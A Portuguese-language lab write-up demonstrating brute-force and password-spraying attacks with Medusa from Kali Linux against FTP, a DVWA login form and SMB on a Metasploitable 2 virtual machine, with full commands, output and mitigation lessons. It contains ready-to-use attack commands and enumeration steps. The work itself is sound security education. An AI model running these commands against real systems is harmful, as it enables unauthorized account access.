# Ataques de Força Bruta com Kali Linux e Medusa

## Resumo e objetivo

Este projeto demonstra, em ambiente controlado (laboratório isolado), como ataques de força bruta e *password spraying* funcionam na prática contra serviços comuns — FTP, um formulário de login web (DVWA) e SMB — usando **Kali Linux** e a ferramenta **Medusa**. O objetivo não é apenas executar os ataques, mas entender sua mecânica para reconhecer sinais de comprometimento e aplicar medidas de mitigação eficazes em sistemas reais.

## Ambiente de laboratório

Duas VMs no VirtualBox, conectadas por uma rede **host-only** (isolada da rede física e da internet):

| Papel | Sistema | IP (laboratório) | Serviços expostos |
| --- | --- | --- | --- |
| Atacante | Kali Linux | 192.168.56.102 | Medusa, Nmap, smbclient, enum4linux |
| Alvo | Metasploitable 2 | 192.168.56.101 | FTP (vsftpd 2.3.4), SMB (Samba 3.0.20), Apache/PHP/MySQL hospedando o DVWA |

Antes dos ataques, um `nmap -sV` confirma quais portas e versões estão ativas no alvo (21/FTP, 22/SSH, 80/HTTP, 139-445/SMB):

```
$ sudo nmap -Pn -n --disable-arp-ping -sV -p 21,22,80,139,445 192.168.56.101

PORT    STATE SERVICE     VERSION
21/tcp  open  ftp         vsftpd 2.3.4
22/tcp  open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)
80/tcp  open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
```

> **Nota de troubleshooting:** em VMs host-only, o Nmap pode travar na fase "ARP Ping Scan"/"Host Discovery"
> mesmo com o alvo respondendo a `ping`. O motivo costuma ser a resolução DNS reversa tentando um
> servidor inacessível. A flag `-n` (desabilita DNS) resolve isso na maioria dos casos.

## Wordlists utilizadas

Listas pequenas e propositalmente simples, combinando usuários/senhas padrão conhecidos do Metasploitable 2 com senhas fracas genéricas — o suficiente para demonstrar o conceito sem depender de listas gigantes (tipo rockyou.txt).

**usuarios.txt**: msfadmin, admin, root, user, service, postgres, sys, klog, backup, guest

**senhas.txt**: msfadmin, password, 123456, toor, admin, root, letmein, qwerty, senha123, batman

**usuarios_smb.txt** — inicialmente genérica, depois atualizada com usuários reais obtidos via `enum4linux` (ver Cenário 3): msfadmin, root, service, backup, postgres, ftp, mysql, telnetd, proftpd, user

## Cenário 1: Força bruta em FTP (vsftpd)

```
medusa -h 192.168.56.101 -U usuarios.txt -P senhas.txt -M ftp -t 4
```

- `-h` endereço do alvo
- `-U` / `-P` arquivos de usuários e senhas
- `-M ftp` módulo do protocolo
- `-t 4` número de threads paralelas (tentativas simultâneas)

O Metasploitable 2 inclui a credencial padrão `msfadmin:msfadmin`, que a combinação das wordlists encontra rapidamente.

**Evidência de execução:**
```
$ medusa -h 192.168.56.101 -U usuarios.txt -P senhas.txt -M ftp -t 4
Medusa v2.3 [http://www.foofus.net] (C) JoMo-Kun / Foofus Networks <jmk@foofus.net>

ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (1 of 10, 0 complete) Password: msfadmin (1 of 10 complete)
ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
```

A credencial `msfadmin:msfadmin` foi encontrada na primeira tentativa, confirmando o uso de uma senha padrão/fraca conhecida do Metasploitable 2.

**Validação manual:**
```
$ ftp 192.168.56.101
Connected to 192.168.56.101.
220 (vsFTPd 2.3.4)
Name (192.168.56.101:kali): msfadmin
331 Please specify the password.
Password:
230 Login successful.
ftp> ls
229 Entering Extended Passive Mode
150 Here comes the directory listing.
drwxr-xr-x    6 1000     1000         4096 Apr 28  2010 vulnerable
226 Directory send OK.
```

O login foi aceito e o diretório `vulnerable` foi listado com sucesso, confirmando acesso real — não apenas um falso positivo do Medusa.

## Cenário 2: Automação de tentativas no formulário web (DVWA)

Com o nível de segurança do DVWA em **low** (sem token anti-CSRF por requisição), é possível automatizar tentativas de login com o módulo `web-form` do Medusa:

```
medusa -h 192.168.56.101 -u admin -P senhas.txt -M web-form \
  -m FORM:"/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed" \
  -m COOKIE:"PHPSESSID=<sessão_capturada>; security=low"
```

- O `PHPSESSID` precisa ser capturado antes (via `curl -s -i http://192.168.56.101/dvwa/login.php | grep -i Set-Cookie`), pois o DVWA associa a sessão ao nível de segurança escolhido.
- `F=Login failed` é a string que identifica uma tentativa malsucedida, usada pelo Medusa para diferenciar acerto de erro.

**Evidência de execução:**
```
$ medusa -h 192.168.56.101 -u admin -P senhas.txt -M web-form \
  -m FORM:"/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed" \
  -m COOKIE:"PHPSESSID=b639c752439bc17b06cf1b6455ddf83f; security=low"
Medusa v2.3 [http://www.foofus.net] (C) JoMo-Kun / Foofus Networks <jmk@foofus.net>

ACCOUNT CHECK: [web-form] Host: 192.168.56.101 (1 of 1, 0 complete) User: admin (1 of 1, 0 complete) Password: msfadmin (1 of 10 complete)
ACCOUNT FOUND: [web-form] Host: 192.168.56.101 User: admin Password: msfadmin [SUCCESS]
```

A credencial `admin:msfadmin` foi encontrada na primeira tentativa — a mesma senha reaproveitada do cenário de FTP, um bom exemplo prático de reuso de credenciais entre sistemas diferentes.

**Limitação observada:** em versões do DVWA com token anti-CSRF por requisição, o Medusa puro não consegue automatizar o ataque, pois o token muda a cada tentativa. Nesse caso, a alternativa é um script próprio (Python + requests) que recaptura o token antes de cada envio, ou o Burp Suite Intruder com uma macro de sessão — um bom exemplo prático de como um controle simples (token por requisição) já eleva bastante o custo de um ataque automatizado.

## Cenário 3: Password spraying em SMB com enumeração

**Enumeração prévia** de usuários e compartilhamentos:
```
enum4linux -a 192.168.56.101
smbclient -L //192.168.56.101/ -N
```

**Password spraying** (uma senha comum testada contra vários usuários, ao invés de várias senhas contra um usuário — reduz o risco de bloqueio de conta por tentativas repetidas):
```
medusa -h 192.168.56.101 -U usuarios_smb.txt -p "msfadmin" -M smbnt -t 2
```

- `-p` (minúsculo) fixa **uma única senha**, testada contra toda a lista de usuários em `-U`
- `-t 2` mantém poucas threads, simulando um ataque mais "discreto" e evitando lockouts em massa

**Evidência de execução:**
```
$ enum4linux -a 192.168.56.101
user:[msfadmin] rid:[0xbb8]
user:[service] rid:[0xbbc]
user:[backup] rid:[0x42c]
user:[postgres] rid:[0x4c0]
... (35 contas enumeradas via RPC, sem autenticação)

$ medusa -h 192.168.56.101 -U usuarios_smb.txt -p "msfadmin" -M smbnt -t 2
ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin (1 of 1 complete)
ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
```

A enumeração via RPC (sem credenciais) já revelou 35 contas do sistema, incluindo contas de serviço (`postgres`, `proftpd`, `telnetd`). No spraying, apenas `msfadmin` reutilizou a senha `msfadmin` — as demais 9 contas testadas (root, service, backup, postgres, ftp, mysql, telnetd, proftpd, user) não bateram, confirmando o comportamento esperado de um spraying real: poucos acertos, mas o suficiente para obter acesso administrativo (`ADMIN$`).

**Validação manual:**
```
$ smbclient -L //192.168.56.101/ -U msfadmin%msfadmin

	Sharename       Type      Comment
	---------       ----      -------
	print$          Disk      Printer Drivers
	tmp             Disk      oh noes!
	opt             Disk
	IPC$            IPC       IPC Service (Samba 3.0.20-Debian)
	ADMIN$          IPC       IPC Service (Samba 3.0.20-Debian)
	msfadmin        Disk      Home Directories
```

O login foi aceito e os compartilhamentos foram listados, incluindo o `ADMIN$` e a home do próprio usuário `msfadmin`, confirmando acesso administrativo real via SMB.

## Conclusão e aprendizados

O laboratório deixou claro que a força bruta é simples de executar quando faltam controles básicos — o FTP com credencial padrão caiu em segundos, enquanto o SMB exigiu enumeração prévia para funcionar e o DVWA mostrou como um único controle (token anti-CSRF) já muda totalmente a viabilidade do ataque automatizado.

A principal lição prática é que nenhuma mitigação isolada basta: lockout sem MFA ainda permite spraying lento; MFA sem monitoramento esconde tentativas em massa que não chegam a comprometer, mas indicam reconhecimento ativo. A defesa em profundidade — combinando política de senha, lockout, MFA e monitoramento — é o que de fato eleva o custo do atacante.

Um achado prático do laboratório reforça esse ponto: a mesma senha `msfadmin` foi válida no FTP, no formulário do DVWA e no SMB. Esse reuso de senha entre sistemas diferentes — comum em ambientes reais, inclusive corporativos — significa que uma única credencial vazada pode comprometer múltiplos serviços de uma vez, o que reforça a importância de políticas que impeçam reuso de senha e de MFA por serviço, não apenas por usuário.
